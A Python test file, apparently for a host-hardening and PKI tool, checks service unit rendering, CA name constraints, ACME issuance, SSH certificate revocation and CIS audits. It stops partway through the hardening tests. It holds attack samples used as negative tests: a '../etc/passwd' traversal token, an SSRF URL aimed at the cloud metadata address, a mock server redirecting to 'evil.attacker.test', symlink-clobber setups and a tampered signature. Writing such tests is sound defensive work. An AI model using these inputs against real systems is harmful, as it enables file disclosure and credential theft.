"""100% offline tests for Phase V5-4 + V5-5 core:
- karak/service.py (`unprivileged` vs `system_enforcer`, `--system` preflight, Windows Task Scheduler XML)
- karak/pki_ca.py (Root/Intermediate CA NameConstraints, ECDSA P-256 & Ed25519 mTLS leaves, <=30% renewal, VAULT_LOCKED, ACME HTTP-01/DNS-01)
- karak/jit_access.py (DB/Cloud/GitHub leases, scoped revocation negative control, OpenSSH Ed25519 cert signer, KRL, cross-OS emitters)
- karak/hardening.py (Linux/macOS/Windows CIS L1/L2, nftables/pf/WFP BLOCK_ONLY, SSH anti-lockout, 05-karak.conf precedence, confirm/rollback, non-interactive gate)
- karak/oss_orchestrator.py (9-tool auto-detect, TOFU pinning, Homebrew 0777 symlink control, writable binary/parent fail, Windows ACL, drift fallback, pure-Python Sigma/log fallbacks)
- karak/playbooks.py (all 10 deterministic playbooks at 0 LLM tokens mapped to ATT&CK/D3FEND/ATLAS/F3/CSF2/AI-RMF)
- karak/risk_engine.py (seeded FAIR Monte Carlo n=2000, CVSS 3.1 + CTEM + CSF 2.0 + D3FEND delta, finite math, CheckState.UNKNOWN widening)
"""

from __future__ import annotations

import base64
import hashlib
import json
import math
import os
import sqlite3
import stat
import subprocess
from collections.abc import Mapping, Sequence
from pathlib import Path
from typing import Any
from xml.etree import ElementTree

import pytest
from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization

from karak import (
    forensics,
    hardening,
    jit_access,
    oss_orchestrator,
    pki_ca,
    playbooks,
    providers,
    risk_engine,
    service,
)
from karak.evidence import CheckState, Reachability


# ============================================================================
# 1. karak/service.py: unprivileged vs system_enforcer + preflight + Win XML
# ============================================================================
def test_service_unprivileged_vs_system_enforcer_systemd(tmp_path: Path) -> None:
    unpriv_cfg = service.ServiceConfig(
        service_name="karak-guard",
        python_executable="/usr/bin/python3",
        db_path=str(tmp_path / "state" / "guard.sqlite"),
        working_directory=str(tmp_path),
    )
    assert unpriv_cfg.privilege_profile == "unprivileged"
    unpriv_unit = service.render_systemd_unit(unpriv_cfg)
    assert "NoNewPrivileges=yes" in unpriv_unit
    assert "ProtectSystem=strict" in unpriv_unit
    assert "ProtectHome=read-only" in unpriv_unit
    assert "PrivateTmp=yes" in unpriv_unit
    assert "ProtectKernelTunables=yes" in unpriv_unit
    assert "CapabilityBoundingSet=\n" in unpriv_unit
    assert '"-I"' in unpriv_unit

    enforcer_cfg = service.ServiceConfig(
        service_name="karak-patrol",
        python_executable="/usr/bin/python3",
        targets=("/srv/app",),
        db_path="/var/lib/karak/guard.sqlite",
        working_directory="/var/lib/karak",
        user="root",
        privilege_profile="system_enforcer",
        mode="patrol",
        server_mode=True,
    )
    enf_unit = service.render_systemd_unit(enforcer_cfg)
    assert "CapabilityBoundingSet=CAP_NET_ADMIN CAP_DAC_READ_SEARCH CAP_KILL" in enf_unit
    assert "PrivateTmp=no" in enf_unit
    assert "ProtectKernelTunables=no" in enf_unit
    assert "MemoryDenyWriteExecute=yes" in enf_unit
    assert "ProtectKernelModules=yes" in enf_unit
    assert "LockPersonality=yes" in enf_unit
    assert "RestrictSUIDSGID=yes" in enf_unit
    assert "/etc/nftables.d" in enf_unit
    assert "/etc/ssh/sshd_config.d" in enf_unit
    assert '"patrol"' in enf_unit and '"--server"' in enf_unit
    assert '"--state-dir"' in enf_unit and '"/var/lib/karak"' in enf_unit
    assert '"--target"' in enf_unit and '"/srv/app"' in enf_unit

    # Specifier escaping (%) and quoting in WorkingDirectory + ReadWritePaths; reject relative paths.
    pct_cfg = service.ServiceConfig(
        service_name="karak-pct",
        python_executable="/usr/bin/python3",
        db_path="/var/lib/karak%1/guard.sqlite",
        working_directory="/var/lib/karak%1",
        extra_read_write_paths=("/var/log/karak %2",),
    )
    pct_unit = service.render_systemd_unit(pct_cfg)
    assert 'WorkingDirectory="/var/lib/karak%%1"' in pct_unit
    assert '"/var/log/karak %%2"' in pct_unit
    with pytest.raises(ValueError, match="systemd_path_must_be_absolute"):
        service.render_systemd_unit(
            service.ServiceConfig(
                service_name="karak-rel",
                python_executable="/usr/bin/python3",
                db_path="relative/guard.sqlite",
                working_directory="/var/lib/karak",
            )
        )


def test_service_system_install_preflight_rejects_user_and_pythonuserbase(tmp_path: Path) -> None:
    res_userbase = service.validate_system_install_preflight(
        "/usr/bin/python3",
        env={"PYTHONUSERBASE": "/home/alice/.local"},
        module_file="/usr/lib/python3/dist-packages/karak/service.py",
        user_site="/home/alice/.local/lib/python3.12/site-packages",
    )
    assert not res_userbase.ok
    assert "pythonuserbase_forbidden_for_system_install" in res_userbase.reasons

    res_usersite = service.validate_system_install_preflight(
        "/usr/bin/python3",
        env={},
        module_file="/home/alice/.local/lib/python3.12/site-packages/karak/service.py",
        user_site="/home/alice/.local/lib/python3.12/site-packages",
    )
    assert not res_usersite.ok
    assert "user_site_install_forbidden_for_system_install" in res_usersite.reasons

    # Temp directory & symlinked executable rejected for --system install.
    res_tmp = service.validate_system_install_preflight(
        "/tmp/python3",
        env={},
        module_file="/usr/lib/python3/dist-packages/karak/service.py",
        user_site="/root/.local/lib/python3.12/site-packages",
    )
    assert not res_tmp.ok
    assert "temp_dir_python_forbidden_for_system_install" in res_tmp.reasons

    real_py = tmp_path / "py_target"
    real_py.write_text("#!/bin/sh\n", encoding="utf-8")
    sym_py = tmp_path / "py_link"
    os.symlink(real_py, sym_py)
    res_sym = service.validate_system_install_preflight(
        str(sym_py),
        env={},
        module_file="/usr/lib/python3/dist-packages/karak/service.py",
        user_site="/root/.local/lib/python3.12/site-packages",
    )
    assert not res_sym.ok
    assert "symlink_python_forbidden_for_system_install" in res_sym.reasons

    with pytest.raises(PermissionError, match="system_install_preflight_failed"):
        service.assert_system_install_preflight(
            "/Users/bob/.venv/bin/python3",
            env={},
            module_file="/Users/bob/karak/karak/service.py",
            user_site="/Users/bob/Library/Python/3.12/lib/python/site-packages",
        )

    res_ok = service.validate_system_install_preflight(
        "/usr/bin/python3",
        env={},
        module_file="/usr/lib/python3/dist-packages/karak/service.py",
        user_site="/root/.local/lib/python3.12/site-packages",
    )
    assert res_ok.ok
    assert res_ok.reasons == ()


def test_service_windows_task_scheduler_xml_and_escaping(tmp_path: Path) -> None:
    sys_cfg = service.ServiceConfig(
        service_name="karak-patrol",
        python_executable=r"C:\Program Files\Python & Tools\python.exe",
        targets=(r"C:\Apps\A&B<Prod>",),
        db_path=r"C:\ProgramData\Karak\guard.sqlite",
        working_directory=r"C:\ProgramData\Karak",
        privilege_profile="system_enforcer",
        mode="patrol",
        server_mode=True,
    )
    sys_xml = service.render_windows_task_xml(sys_cfg)
    assert 'encoding="UTF-8"' in sys_xml
    root = ElementTree.fromstring(sys_xml)
    assert root.tag.endswith("}Task")
    assert r"NT AUTHORITY\SYSTEM" in sys_xml
    assert "<RunLevel>HighestAvailable</RunLevel>" in sys_xml
    assert "<BootTrigger>" in sys_xml
    assert "Python &amp; Tools" in sys_xml

    unpriv_cfg = service.ServiceConfig(
        service_name="karak-guard",
        python_executable=r"C:\Python312\python.exe",
        targets=(r"C:\Work\repo&1<tag>",),
        db_path=r"C:\ProgramData\Karak\guard.sqlite",
        working_directory=r"C:\ProgramData\Karak",
        user="karaksvc",
        privilege_profile="unprivileged",
    )
    unpriv_xml = service.render_windows_task_xml(unpriv_cfg)
    assert 'encoding="UTF-8"' in unpriv_xml
    root_u = ElementTree.fromstring(unpriv_xml)
    assert root_u.tag.endswith("}Task")
    assert "<RunLevel>LeastPrivilege</RunLevel>" in unpriv_xml
    assert "<UserId>karaksvc</UserId>" in unpriv_xml
    assert "repo&amp;1&lt;tag&gt;" in unpriv_xml

    installed = service.install_service_unit(
        unpriv_cfg,
        platform_name="windows",
        target_dir=tmp_path / "tasks",
    )
    assert installed.name == "karak-guard.xml"
    assert installed.is_file()
    assert service.uninstall_service_unit("karak-guard", platform_name="windows", target_dir=tmp_path / "tasks") is True
    assert not installed.exists()

    # Pre-placed symlink at install destination MUST be rejected without clobbering target!
    victim = tmp_path / "victim.txt"
    victim.write_text("UNTOUCHED", encoding="utf-8")
    tasks_dir = tmp_path / "tasks"
    tasks_dir.mkdir(exist_ok=True)
    os.symlink(victim, tasks_dir / "karak-guard.xml")
    with pytest.raises(PermissionError, match="symlink_destination_forbidden"):
        service.install_service_unit(unpriv_cfg, platform_name="windows", target_dir=tasks_dir)
    assert victim.read_text(encoding="utf-8") == "UNTOUCHED"


# ============================================================================
# 2. karak/pki_ca.py: Root/Intermediate CA, NameConstraints, Renewal, VAULT_LOCKED, ACME
# ============================================================================
def test_pki_ca_hierarchy_name_constraints_and_mtls_leaves() -> None:
    db = sqlite3.connect(":memory:")
    now = 1_770_000_000
    bundle = pki_ca.create_ca_hierarchy(
        db,
        permitted_dns_domains=(".karak.internal",),
        permitted_ip_cidrs=("127.0.0.0/8",),
        excluded_dns_domains=("forbidden.karak.internal",),
        key_algorithm="ecdsa_p256",
        now=now,
    )
    # Verify NameConstraints extension is present and critical on intermediate CA.
    inter_cert = x509.load_pem_x509_certificate(bundle.intermediate_cert.cert_pem)
    nc_ext = inter_cert.extensions.get_extension_for_class(x509.NameConstraints)
    assert nc_ext.critical is True

    # Issue ECDSA P-256 and Ed25519 short-lived mTLS leaves.
    leaf_ec = pki_ca.issue_mtls_leaf_certificate(
        db,
        issuer_cert_pem=bundle.intermediate_cert.cert_pem,
        issuer_key_pem=bundle.intermediate_cert.private_key_pem,
        common_name="api.karak.internal",
        dns_sans=("api.karak.internal",),
        ip_sans=("127.0.0.1",),
        key_algorithm="ecdsa_p256",
        ttl_seconds=24 * 3600,
        issuer_cert_id=bundle.intermediate_cert.cert_id,
        now=now,
    )
    ok, errs = pki_ca.verify_leaf_chain(
        leaf_ec.cert_pem,
        bundle.intermediate_cert.cert_pem,
        bundle.root_cert.cert_pem,
        now=now + 60,
    )
    assert ok and errs == ()

    leaf_ed = pki_ca.issue_mtls_leaf_certificate(
        db,
        issuer_cert_pem=bundle.intermediate_cert.cert_pem,
        issuer_key_pem=bundle.intermediate_cert.private_key_pem,
        common_name="worker.karak.internal",
        dns_sans=("worker.karak.internal",),
        key_algorithm="ed25519",
        ttl_seconds=7 * 24 * 3600,
        issuer_cert_id=bundle.intermediate_cert.cert_id,
        now=now,
    )
    ok_ed, errs_ed = pki_ca.verify_leaf_chain(
        leaf_ed.cert_pem,
        bundle.intermediate_cert.cert_pem,
        bundle.root_cert.cert_pem,
        now=now + 60,
    )
    assert ok_ed and errs_ed == ()

    # Enforce NameConstraints: unpermitted domain & excluded domain & unpermitted IP fail.
    with pytest.raises(ValueError, match="name_constraint_violation"):
        pki_ca.issue_mtls_leaf_certificate(
            db,
            issuer_cert_pem=bundle.intermediate_cert.cert_pem,
            issuer_key_pem=bundle.intermediate_cert.private_key_pem,
            common_name="evil.example.com",
            dns_sans=("evil.example.com",),
            now=now,
        )
    with pytest.raises(ValueError, match="name_constraint_violation"):
        pki_ca.issue_mtls_leaf_certificate(
            db,
            issuer_cert_pem=bundle.intermediate_cert.cert_pem,
            issuer_key_pem=bundle.intermediate_cert.private_key_pem,
            common_name="sub.forbidden.karak.internal",
            dns_sans=("sub.forbidden.karak.internal",),
            now=now,
        )
    with pytest.raises(ValueError, match="invalid_leaf_ttl"):
        pki_ca.issue_mtls_leaf_certificate(
            db,
            issuer_cert_pem=bundle.intermediate_cert.cert_pem,
            issuer_key_pem=bundle.intermediate_cert.private_key_pem,
            common_name="api.karak.internal",
            ttl_seconds=8 * 24 * 3600,
            now=now,
        )


def test_pki_auto_renewal_and_vault_locked_degradation(tmp_path: Path) -> None:
    db = sqlite3.connect(":memory:")
    t0 = 1_770_000_000
    bundle = pki_ca.create_ca_hierarchy(db, now=t0)
    leaf = pki_ca.issue_mtls_leaf_certificate(
        db,
        issuer_cert_pem=bundle.intermediate_cert.cert_pem,
        issuer_key_pem=bundle.intermediate_cert.private_key_pem,
        common_name="svc.karak.internal",
        ttl_seconds=10_000,
        now=t0,
    )

    # At 50% remaining TTL -> NOT_DUE
    res_early = pki_ca.check_and_renew_due_certificates(
        db,
        now=t0 + 5_000,
        issuer_cert_pem=bundle.intermediate_cert.cert_pem,
        issuer_key_loader=lambda: bundle.intermediate_cert.private_key_pem,
    )
    assert len(res_early) == 1
    assert res_early[0].status == "NOT_DUE"

    # At 25% remaining TTL with VAULT_LOCKED -> PKI_RENEWAL_DEFERRED_VAULT_LOCKED (UNKNOWN)
    class LockedVaultStub:
        vault_state = "VAULT_LOCKED"

    res_locked = pki_ca.check_and_renew_due_certificates(
        db,
        now=t0 + 7_500,
        issuer_cert_pem=bundle.intermediate_cert.cert_pem,
        issuer_key_loader=lambda: bundle.intermediate_cert.private_key_pem,
        vault=LockedVaultStub(),
    )
    assert len(res_locked) == 1
    assert res_locked[0].status == "DEFERRED"
    assert res_locked[0].reason_code == pki_ca.VAULT_LOCKED_CODE
    assert res_locked[0].check_state == CheckState.UNKNOWN

    # Real providers.VaultLockedError from issuer_key_loader degrades cleanly without crashing!
    def _raise_vault_locked() -> bytes:
        raise providers.VaultLockedError("vault_locked_in_daemon")

    res_vle = pki_ca.check_and_renew_due_certificates(
        db,
        now=t0 + 7_550,
        issuer_cert_pem=bundle.intermediate_cert.cert_pem,
        issuer_key_loader=_raise_vault_locked,
        vault_state="UNLOCKED",
    )
    assert len(res_vle) == 1
    assert res_vle[0].status == "DEFERRED"
    assert res_vle[0].reason_code == pki_ca.VAULT_LOCKED_CODE
    assert res_vle[0].check_state == CheckState.UNKNOWN

    # write_pem_atomic MUST reject pre-placed symlink without clobbering target!
    victim = tmp_path / "pem_victim.txt"
    victim.write_bytes(b"KEEP_ME")
    sym_dest = tmp_path / "leaf.pem"
    os.symlink(victim, sym_dest)
    with pytest.raises(PermissionError, match="symlink_destination_forbidden"):
        pki_ca.write_pem_atomic(sym_dest, leaf.cert_pem)
    assert victim.read_bytes() == b"KEEP_ME"

    # Once vault unlocks -> renews cleanly, old cert marked RENEWED, new cert ACTIVE
    res_renewed = pki_ca.check_and_renew_due_certificates(
        db,
        now=t0 + 7_600,
        issuer_cert_pem=bundle.intermediate_cert.cert_pem,
        issuer_key_loader=lambda: bundle.intermediate_cert.private_key_pem,
        vault_state="UNLOCKED",
    )
    assert len(res_renewed) == 1
    assert res_renewed[0].status == "RENEWED"
    assert res_renewed[0].new_cert is not None
    assert res_renewed[0].new_cert.cert_id != leaf.cert_id
    row_old = db.execute("SELECT status FROM pki_certificates WHERE cert_id=?", (leaf.cert_id,)).fetchone()
    assert row_old[0] == "RENEWED"


def test_pki_acme_http01_and_dns01_offline_transport() -> None:
    db = sqlite3.connect(":memory:")
    t0 = 1_770_000_000
    bundle = pki_ca.create_ca_hierarchy(db, permitted_dns_domains=(".example.test",), now=t0)
    inter_cert = x509.load_pem_x509_certificate(bundle.intermediate_cert.cert_pem)
    inter_key = pki_ca.load_private_key_pem(bundle.intermediate_cert.private_key_pem)

    issued_certs: dict[str, bytes] = {}
    nonce_counter = [0]

    def mock_transport(method: str, url: str, _headers: Mapping[str, str], body: bytes) -> pki_ca.AcmeHttpResponse:
        nonce_counter[0] += 1
        nonce_hdr = {"Replay-Nonce": f"nonce-{nonce_counter[0]}"}
        if method == "GET" and url.endswith("/directory"):
            doc = {
                "newNonce": "https://acme.test/new-nonce",
                "newAccount": "https://acme.test/new-acct",
                "newOrder": "https://acme.test/new-order",
            }
            return pki_ca.AcmeHttpResponse(200, nonce_hdr, json.dumps(doc).encode())
        if method == "HEAD" and url.endswith("/new-nonce"):
            return pki_ca.AcmeHttpResponse(200, nonce_hdr, b"")
        if url.endswith("/new-acct"):
            return pki_ca.AcmeHttpResponse(201, {**nonce_hdr, "Location": "https://acme.test/acct/1"}, b'{"status":"valid"}')
        if url.endswith("/new-order"):
            doc = {
                "status": "pending",
                "authorizations": ["https://acme.test/authz/1"],
                "finalize": "https://acme.test/order/1/finalize",
            }
            return pki_ca.AcmeHttpResponse(201, {**nonce_hdr, "Location": "https://acme.test/order/1"}, json.dumps(doc).encode())
        if url.endswith("/authz/1"):
            doc = {
                "identifier": {"type": "dns", "value": "app.example.test"},
                "challenges": [
                    {"type": "http-01", "url": "https://acme.test/chal/http", "token": "tok-http-1234567890"},
                    {"type": "dns-01", "url": "https://acme.test/chal/dns", "token": "tok-dns-4567890123"},
                ],
            }
            return pki_ca.AcmeHttpResponse(200, nonce_hdr, json.dumps(doc).encode())
        if "/chal/" in url:
            return pki_ca.AcmeHttpResponse(200, nonce_hdr, b'{"status":"valid"}')
        if url.endswith("/finalize"):
            jws = json.loads(body.decode())
            pad = "=" * (-len(jws["payload"]) % 4)
            payload = json.loads(base64.urlsafe_b64decode(jws["payload"] + pad).decode())
            csr_pad = "=" * (-len(payload["csr"]) % 4)
            csr = x509.load_der_x509_csr(base64.urlsafe_b64decode(payload["csr"] + csr_pad))
            cert = (
                x509.CertificateBuilder()
                .subject_name(csr.subject)
                .issuer_name(inter_cert.subject)
                .public_key(csr.public_key())
                .serial_number(x509.random_serial_number())
                .not_valid_before(pki_ca._utc_from_ts(t0))
                .not_valid_after(pki_ca._utc_from_ts(t0 + 86400))
                .add_extension(x509.BasicConstraints(ca=False, path_length=None), critical=True)
                .sign(inter_key, hashes.SHA256())
            )
            cert_url = f"https://acme.test/cert/{nonce_counter[0]}"
            issued_certs[cert_url] = cert.public_bytes(serialization.Encoding.PEM)
            return pki_ca.AcmeHttpResponse(200, nonce_hdr, json.dumps({"status": "valid", "certificate": cert_url}).encode())
        if url in issued_certs:
            return pki_ca.AcmeHttpResponse(200, nonce_hdr, issued_certs[url])
        return pki_ca.AcmeHttpResponse(404, nonce_hdr, b"not found")

    client = pki_ca.AcmeClient(directory_url="https://acme.test/directory", transport=mock_transport, contact_email="ops@example.test")

    http_served: dict[str, str] = {}
    order_http = client.obtain_certificate(
        ["app.example.test"],
        challenge_type="http-01",
        http01_responder=lambda d, tok, key_auth: http_served.__setitem__(f"{d}:{tok}", key_auth),
        db=db,
        now=t0,
    )
    assert "app.example.test:tok-http-1234567890" in http_served
    assert order_http.cert_record is not None and order_http.cert_record.role == "acme_leaf"

    dns_served: dict[str, str] = {}
    order_dns = client.obtain_certificate(
        ["app.example.test"],
        challenge_type="dns-01",
        dns01_responder=lambda _d, fqdn, txt: dns_served.__setitem__(fqdn, txt),
        db=db,
        now=t0,
    )
    assert "_acme-challenge.app.example.test" in dns_served
    assert dns_served["_acme-challenge.app.example.test"] == client.compute_dns01_txt_value("tok-dns-4567890123")
    assert order_dns.cert_record is not None

    # ACME token strict validation rejects short / traversal tokens.
    with pytest.raises(ValueError, match="invalid_acme_token"):
        client.compute_key_authorization("short")
    with pytest.raises(ValueError, match="invalid_acme_token"):
        client.compute_key_authorization("../etc/passwd/1234567890")

    # ACME SSRF protection rejects IMDS/private URLs AND cross-origin server redirects!
    with pytest.raises(PermissionError, match="acme_ssrf_blocked"):
        pki_ca.AcmeClient(directory_url="https://169.254.169.254/directory", transport=mock_transport)

    def evil_redirect_transport(method: str, url: str, _headers: Mapping[str, str], _body: bytes) -> pki_ca.AcmeHttpResponse:
        if method == "GET" and url.endswith("/directory"):
            doc = {
                "newNonce": "https://acme.test/new-nonce",
                "newAccount": "https://evil.attacker.test/new-acct",
                "newOrder": "https://acme.test/new-order",
            }
            return pki_ca.AcmeHttpResponse(200, {"Replay-Nonce": "n1"}, json.dumps(doc).encode())
        return pki_ca.AcmeHttpResponse(200, {"Replay-Nonce": "n2"}, b"{}")

    evil_client = pki_ca.AcmeClient(directory_url="https://acme.test/directory", transport=evil_redirect_transport)
    with pytest.raises(PermissionError, match="acme_ssrf_origin_mismatch"):
        evil_client.obtain_certificate(["app.example.test"], http01_responder=lambda *_: None)


# ============================================================================
# 3. karak/jit_access.py: Scoped JIT Leases + OpenSSH Cert Signer + KRL + Emitters
# ============================================================================
def test_jit_leases_strict_scoped_revocation_preserves_unrelated_leases() -> None:
    db = sqlite3.connect(":memory:")
    t0 = 1_770_000_000

    # Issue leases across multiple principals and sessions.
    l_alice_s1 = jit_access.issue_jit_lease(
        db, target_kind="db", principal="alice", session_id="sess-1", scope={"db": "prod_ro"}, ttl_seconds=600, now=t0
    )
    l_alice_s2 = jit_access.issue_jit_lease(
        db, target_kind="github", principal="alice", session_id="sess-2", scope={"repo": "org/app"}, ttl_seconds=900, now=t0
    )
    l_bob_s1 = jit_access.issue_jit_lease(
        db, target_kind="cloud_sts", principal="bob", session_id="sess-1", scope={"role": "readonly"}, ttl_seconds=900, now=t0
    )

    # Hard cap > 3600s rejected
    with pytest.raises(ValueError, match="invalid_jit_ttl"):
        jit_access.issue_jit_lease(db, target_kind="db", principal="alice", scope={}, ttl_seconds=3601, now=t0)

    # Unscoped revocation rejected
    with pytest.raises(ValueError, match="scoped_revocation_requires"):
        jit_access.revoke_jit_leases(db, principal="alice")

    # Scoped revocation of (alice, sess-1) MUST leave (alice, sess-2) and (bob, sess-1) ACTIVE!
    rep = jit_access.revoke_jit_leases(db, principal="alice", session_id="sess-1", now=t0 + 10)
    assert rep.revoked_lease_ids == (l_alice_s1.lease_id,)
    assert jit_access.is_jit_lease_active(db, l_alice_s1.lease_id, now=t0 + 15) is False
    assert jit_access.is_jit_lease_active(db, l_alice_s2.lease_id, now=t0 + 15) is True
    assert jit_access.is_jit_lease_active(db, l_bob_s1.lease_id, now=t0 + 15) is True

    # Expiry sweep marks expired leases EXPIRED
    expired_count = jit_access.sweep_expired_jit_leases(db, now=t0 + 1000)
    assert expired_count == 2
    assert jit_access.is_jit_lease_active(db, l_bob_s1.lease_id, now=t0 + 1000) is False


def test_ssh_ca_cert_signing_krl_revocation_and_daemon_isolation() -> None:
    db = sqlite3.connect(":memory:")
    t0 = 1_770_000_000
    ca_priv_pem, ca_pub_openssh = jit_access.generate_ssh_ed25519_keypair("karak-ca")
    _, user1_pub = jit_access.generate_ssh_ed25519_keypair("alice@host")
    _, user2_pub = jit_access.generate_ssh_ed25519_keypair("bob@host")

    # Daemon-side verifier NEVER holds private key or signing methods.
    verifier = jit_access.SshCaVerifier(ca_pub_openssh)
    assert not hasattr(verifier, "sign_certificate")
    assert not hasattr(verifier, "_signer")

    with jit_access.SshCaSigner.from_private_pem(ca_priv_pem) as signer:
        cert1 = signer.sign_certificate(
            db,
            subject_public_key_openssh=user1_pub,
            principals=("alice", "ops"),
            cert_type="user",
            session_id="ssh-s1",
            ttl_seconds=900,
            now=t0,
        )
        cert2 = signer.sign_certificate(
            db,
            subject_public_key_openssh=user2_pub,
            principals=("bob",),
            cert_type="user",
            session_id="ssh-s2",
            ttl_seconds=600,
            now=t0,
        )
        host_cert = signer.sign_certificate(
            db,
            subject_public_key_openssh=user2_pub,
            principals=("web01.karak.internal",),
            cert_type="host",
            ttl_seconds=900,
            now=t0,
        )
        # TTL > 15m (900s) rejected
        with pytest.raises(ValueError, match="invalid_ssh_cert_ttl"):
            signer.sign_certificate(
                db,
                subject_public_key_openssh=user1_pub,
                principals=("alice",),
                ttl_seconds=901,
                now=t0,
            )

    # Signer closed after context exit
    with pytest.raises(RuntimeError, match="ssh_ca_signer_closed"):
        signer.sign_certificate(db, subject_public_key_openssh=user1_pub, principals=("alice",), now=t0)

    assert cert1.cert_line.startswith("ssh-ed25519-cert-v01@openssh.com ")
    ok1, parsed1, errs1 = verifier.verify_cert(cert1.cert_line, db=db, now=t0 + 60, expected_principal="alice")
    assert ok1 and errs1 == () and parsed1.signature_valid and parsed1.serial == cert1.serial

    ok_host, parsed_host, _ = verifier.verify_cert(
        host_cert.cert_line, db=db, now=t0 + 60, expected_principal="web01.karak.internal", expected_type="host"
    )
    assert ok_host and parsed_host.cert_type == "host"

    # Wrong principal fails
    ok_bad_p, _, errs_bad_p = verifier.verify_cert(cert1.cert_line, db=db, now=t0 + 60, expected_principal="root")
    assert not ok_bad_p and "principal_not_authorized" in errs_bad_p

    # Revoke cert1 via SECONDARY principal ("ops" on ("alice", "ops")) -> cert1 revoked, cert2 stays valid!
    revoked_serials = jit_access.revoke_ssh_jit_leases(db, principal="ops", session_id="ssh-s1", now=t0 + 120)
    assert revoked_serials == (cert1.serial,)
    krl_bytes, krl_spec = jit_access.build_openssh_krl(db, ca_pub_openssh, now=t0 + 120)
    assert krl_bytes.startswith(b"KRL\n")
    assert f"serial: {cert1.serial}" in krl_spec

    ok1_after, _, errs1_after = verifier.verify_cert(cert1.cert_line, krl_bytes=krl_bytes, now=t0 + 125, expected_principal="alice")
    assert not ok1_after and "certificate_revoked_in_krl" in errs1_after

    ok2_after, _, errs2_after = verifier.verify_cert(cert2.cert_line, krl_bytes=krl_bytes, now=t0 + 125, expected_principal="bob")
    assert ok2_after and errs2_after == ()

    # Fail-closed verification on critical_options (unrecognized, source-address, force-command) + trailing sig bytes.
    with jit_access.SshCaSigner.from_private_pem(ca_priv_pem) as signer2:
        crit_cert = signer2.sign_certificate(
            db,
            subject_public_key_openssh=user1_pub,
            principals=("alice",),
            critical_options={"source-address": "10.0.0.0/24", "force-command": "/usr/bin/id"},
            session_id="ssh-crit",
            ttl_seconds=300,
            now=t0,
        )
        unk_crit_cert = signer2.sign_certificate(
            db,
            subject_public_key_openssh=user1_pub,
            principals=("alice",),
            critical_options={"custom-unknown-opt": "1"},
            session_id="ssh-unk",
            ttl_seconds=300,
            now=t0,
        )
    ok_missing_ctx, _, errs_missing_ctx = jit_access.parse_and_verify_ssh_cert(
        crit_cert.cert_line, ca_pub_openssh, now=t0 + 10, expected_principal="alice"
    )
    assert not ok_missing_ctx
    assert "unsatisfied_critical_option:source-address" in errs_missing_ctx
    assert "unsatisfied_critical_option:force-command" in errs_missing_ctx

    ok_good_ctx, _, errs_good_ctx = jit_access.parse_and_verify_ssh_cert(
        crit_cert.cert_line,
        ca_pub_openssh,
        now=t0 + 10,
        expected_principal="alice",
        source_ip="10.0.0.42",
        command="/usr/bin/id",
    )
    assert ok_good_ctx and errs_good_ctx == ()

    ok_unk, _, errs_unk = jit_access.parse_and_verify_ssh_cert(
        unk_crit_cert.cert_line, ca_pub_openssh, now=t0 + 10, expected_principal="alice"
    )
    assert not ok_unk and "unrecognized_critical_option:custom-unknown-opt" in errs_unk

    # Tamper signature_outer with trailing bytes -> rejected!
    raw_blob = base64.b64decode(cert2.cert_line.split()[1])
    sig_len = int.from_bytes(raw_blob[-4:], "big")
    # Locate sig_outer by unpacking up to the last length-prefixed field.
    off_scan = 0
    last_off = 0
    while off_scan < len(raw_blob):
        last_off = off_scan
        field_len = int.from_bytes(raw_blob[off_scan : off_scan + 4], "big")
        if last_off + 4 + field_len == len(raw_blob):
            break
        # Walk fixed fields via unpacker
        off_scan = len(raw_blob)
    _ = sig_len
    # Rebuild a cert blob with 2 trailing garbage bytes appended inside sig_outer.
    parts_b = base64.b64decode(cert2.cert_line.split()[1])
    # sig_outer is the last length-prefixed string: Ed25519 sig_outer is 4+11+4+64 = 83 bytes.
    assert int.from_bytes(parts_b[-87:-83], "big") == 83
    sig_outer_tampered = parts_b[-83:] + b"\x00\x01"
    tampered_blob = parts_b[:-87] + len(sig_outer_tampered).to_bytes(4, "big") + sig_outer_tampered
    tampered_line = f"ssh-ed25519-cert-v01@openssh.com {base64.b64encode(tampered_blob).decode('ascii')}"
    ok_trail, _, errs_trail = jit_access.parse_and_verify_ssh_cert(
        tampered_line, ca_pub_openssh, now=t0 + 10, expected_principal="bob"
    )
    assert not ok_trail and "signature_trailing_bytes" in errs_trail

    # Cross-OS SSH JIT config emitters
    lnx_cfg = jit_access.render_linux_ssh_jit_config()
    assert "/etc/ssh/sshd_config.d/05-karak.conf" in lnx_cfg
    assert "/etc/pam.d/karak-sshd" in lnx_cfg
    assert "AuthorizedKeysFile .ssh/authorized_keys" in lnx_cfg["/etc/ssh/sshd_config.d/05-karak.conf"]

    mac_cfg = jit_access.render_macos_ssh_jit_config()
    assert "/etc/ssh/sshd_config.d/05-karak.conf" in mac_cfg
    assert "AuthorizedKeysFile .ssh/authorized_keys" in mac_cfg["/etc/ssh/sshd_config.d/05-karak.conf"]

    win_cfg = jit_access.render_windows_ssh_jit_config(enforce_jit_only=False)
    win_text = next(iter(win_cfg.values()))
    assert "UsePAM" not in win_text
    assert "Match Group administrators" in win_text
    assert "administrators_authorized_keys" in win_text
    # TrustedUserCAKeys & RevokedKeys MUST resolve concrete PROGRAMDATA path, NOT __PROGRAMDATA__!
    for line in win_text.splitlines():
        if line.startswith(("TrustedUserCAKeys ", "RevokedKeys ")):
            assert "__PROGRAMDATA__" not in line

    win_jit_only = next(iter(jit_access.render_windows_ssh_jit_config(enforce_jit_only=True).values()))
    assert "AuthorizedKeysFile none" in win_jit_only
    assert "administrators_authorized_keys" not in win_jit_only


# ============================================================================
# 4. karak/hardening.py: Linux/macOS/Windows CIS, Firewalls, SSH Anti-Lockout
# ============================================================================
def test_hardening_cis_audits_linux_macos_windows_and_unknown_degradation() -> None:
    # Linux L2 passing
    def lnx_runner(argv: Sequence[str]) -> hardening.CommandResult:
        cmd = " ".join(argv)
        if "randomize_va_space" in cmd:
            return hardening.CommandResult(0, "2\n")
        if "rp_filter" in cmd:
            return hardening.CommandResult(0, "1\n")
        if "tcp_syncookies" in cmd:
            return hardening.CommandResult(0, "1\n")
        if "ptrace_scope" in cmd:
            return hardening.CommandResult(0, "1\n")
        if "kptr_restrict" in cmd:
            return hardening.CommandResult(0, "2\n")
        if argv == ["nft", "list", "ruleset"]:
            return hardening.CommandResult(0, "table inet karak_guard { chain input { policy drop; } }\n")
        if argv == ["systemctl", "is-active", "auditd"]:
            return hardening.CommandResult(0, "active\n")
        return hardening.CommandResult(1, "")

    lnx_files = {"/etc/ssh/sshd_config": "PermitRootLogin no\nPasswordAuthentication no\n"}
    rep_lnx = hardening.audit_cis_posture(
        platform_name="linux",
